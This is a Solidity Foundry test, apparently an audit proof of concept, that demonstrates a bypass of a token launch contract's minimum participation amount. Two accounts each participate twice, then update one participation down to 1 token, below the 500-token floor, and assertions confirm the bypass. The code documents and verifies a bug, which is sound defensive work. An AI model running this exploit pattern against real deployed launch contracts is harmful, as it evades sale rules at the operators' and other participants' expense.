// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_128_L11b1_r2 is ExhibitHarness {
    bytes32 constant PART_A = "partA_user1";
    bytes32 constant PART_B = "partB_user1";
    bytes32 constant PART_C = "partC_user2";
    bytes32 constant PART_D = "partD_user2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _attacker(user2);
        _setupLaunchGroup();

        // user1: two participations of 1000 tokens each (same userId)
        _participate(user1, PART_A, testUserId, 1000e18);
        _participate(user1, PART_B, testUserId, 1000e18);
        // user2: same pattern, different userId (repeatable across accounts)
        _participate(user2, PART_C, "userId_user2", 1000e18);
        _participate(user2, PART_D, "userId_user2", 1000e18);

        // Update one participation down to 1 token (below min 500)
        _updateBelowMin(user1, PART_A, testUserId, "newA_user1");
        _updateBelowMin(user2, PART_C, "userId_user2", "newC_user2");

        uint256 min = 500e18;
        assertTrue(launch.getParticipationInfo("newA_user1").tokenAmount == 1e18, "user1 bypass failed");
        assertTrue(launch.getParticipationInfo("newA_user1").tokenAmount < min, "user1 below-min not achieved");
        assertTrue(launch.getParticipationInfo("newC_user2").tokenAmount == 1e18, "user2 bypass failed");
        assertTrue(launch.getParticipationInfo("newC_user2").tokenAmount < min, "user2 below-min not achieved");
    }

    function _participate(address who, bytes32 partId, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: who,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(who);
        currency.approve(address(launch), tokenAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateBelowMin(address who, bytes32 prevId, bytes32 userId, bytes32 newId) private {
        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: who,
            tokenAmount: 1e18, // below minTokenAmountPerUser (500e18)
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(who);
        (bool ok,) = address(launch).call(abi.encodeCall(Launch.updateParticipation, (ureq, usig)));
        assertTrue(ok, "update below min should succeed if bug exists");
    }
}
